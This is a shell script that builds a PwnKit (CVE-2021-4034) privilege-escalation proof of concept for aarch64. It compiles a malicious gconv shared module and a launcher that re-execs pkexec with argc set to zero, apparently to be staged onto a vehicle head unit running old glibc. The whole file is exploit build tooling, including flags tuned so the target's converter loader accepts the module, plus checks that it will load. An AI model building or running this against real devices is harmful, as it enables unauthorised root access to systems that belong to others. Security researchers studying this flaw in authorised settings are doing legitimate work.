#!/bin/sh
# build_pwnkit.sh — build the CVE-2021-4034 PoC for aarch64, ON THE PI (the HU has no compiler).
# Both halves come from the single pwnkit_gconv.c:
#   pwnkit-gconv.so  — evil gconv module (freestanding: -DSHARED, raw syscalls, no libc/CRT/notes)
#   pwnkit-launcher  — launcher (normal libc; re-execs pkexec with argc==0)
# Output goes to ../bin/ under the exact names config.sh / preflight.sh / run-*.sh expect.
set -eu
HERE="$(cd "$(dirname "$0")" && pwd)"
SRC="$HERE/pwnkit_gconv.c"
[ -f "$SRC" ] || { echo "cannot find pwnkit_gconv.c (expected next to this script)"; exit 1; }
BIN="$HERE/../bin"; mkdir -p "$BIN"
GCONV="$BIN/pwnkit-gconv.so"; LAUNCH="$BIN/pwnkit-launcher"

# Pick whatever aarch64 gcc the Pi has. On a native aarch64 Pi, cc works.
CC="${CC:-aarch64-linux-gnu-gcc}"
command -v "$CC" >/dev/null 2>&1 || CC=cc
echo "[build] using CC=$CC  src=$SRC  out=$BIN"

# evil gconv module: FREESTANDING (raw syscalls, no libc/CRT/notes) so glibc 2.21's converter
# dlopen accepts it. -DSHARED selects the module half. Flags strip the things that made the first
# attempt fail ("could not open converter"): GNU-property BTI/PAC notes, CRT, stack-protector; sysv hash.
"$CC" -shared -fPIC -DSHARED -nostdlib -ffreestanding -fno-stack-protector \
      -mbranch-protection=none -fno-builtin \
      -Wl,--hash-style=sysv -Wl,-z,noexecstack -Wl,-z,norelro \
      -o "$GCONV" "$SRC"
# belt-and-suspenders: strip any compiler-emitted GNU-property (BTI/PAC) note old glibc might choke on.
objcopy --remove-section .note.gnu.property "$GCONV" 2>/dev/null || true
strip --strip-unneeded "$GCONV" 2>/dev/null || true
# launcher: normal libc (ran fine on the HU's glibc 2.21). Re-execs pkexec, argc==0.
"$CC" -O2 -o "$LAUNCH" "$SRC"

echo "[build] done:"
ls -la "$GCONV" "$LAUNCH"
file "$GCONV" "$LAUNCH" 2>/dev/null || true

echo "[verify] module must export gconv + gconv_init:"
readelf -sW "$GCONV" 2>/dev/null | grep -E ' (gconv|gconv_init)$' || { echo "FAIL: missing gconv/gconv_init export"; exit 2; }

echo "[verify] module must have ZERO glibc dependency (the original failure cause):"
# grep -c exits 1 when the count is 0 — which is the GOOD case here — so `|| true` keeps the 0 and
# stops `set -e` from aborting the script on success.
NEEDED=$(readelf -dW "$GCONV" 2>/dev/null | grep -c 'NEEDED' || true)
GLIBCV=$(readelf -VW "$GCONV" 2>/dev/null | grep -c 'GLIBC_' || true)
PROP=$(readelf -nW "$GCONV" 2>/dev/null | grep -ci 'GNU_PROPERTY\|BTI\|PAC' || true)
echo "   DT_NEEDED=$NEEDED  GLIBC_version_refs=$GLIBCV  GNU_property_notes=$PROP  (all must be 0)"
if [ "$NEEDED" != 0 ] || [ "$GLIBCV" != 0 ] || [ "$PROP" != 0 ]; then
  echo "FAIL: module still carries a dependency/note that glibc 2.21's converter-dlopen may reject."
  echo "      Inspect readelf -d/-V/-n above; do NOT ship until all three are 0."
  exit 3
fi
echo "[build] OK — freestanding module, no deps; staged in $BIN/ as pwnkit-gconv.so + pwnkit-launcher."
echo "[build] setup.sh stages these to the HU over the channel; preflight checks they're present."
